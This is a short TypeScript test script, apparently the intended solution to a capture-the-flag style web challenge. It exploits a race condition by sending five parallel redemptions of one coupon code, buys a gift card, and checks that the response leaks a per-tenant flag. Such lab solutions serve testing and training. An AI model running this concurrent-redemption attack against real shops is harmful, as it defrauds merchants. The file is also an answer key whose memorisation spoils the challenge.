import { assert, type Ctx } from '../../cli/harness.ts';

export default async function intended(ctx: Ctx) {
  const c = await ctx.enter('u_student1');
  assert((await c.get('/workbench')).status === 200, 'workbench page renders');
  await Promise.all([1, 2, 3, 4, 5].map(() => c.post('/api/coupon/redeem', { code: 'WELCOME10' })));
  const r = await c.post('/api/gift-card/buy', {});
  assert(r.status < 300, 'exploit response status ' + r.status);
  assert(
    r.text.includes(ctx.flag('u_student1')),
    'exploit must reveal this tenant flag: ' + r.text.slice(0, 200),
  );
}
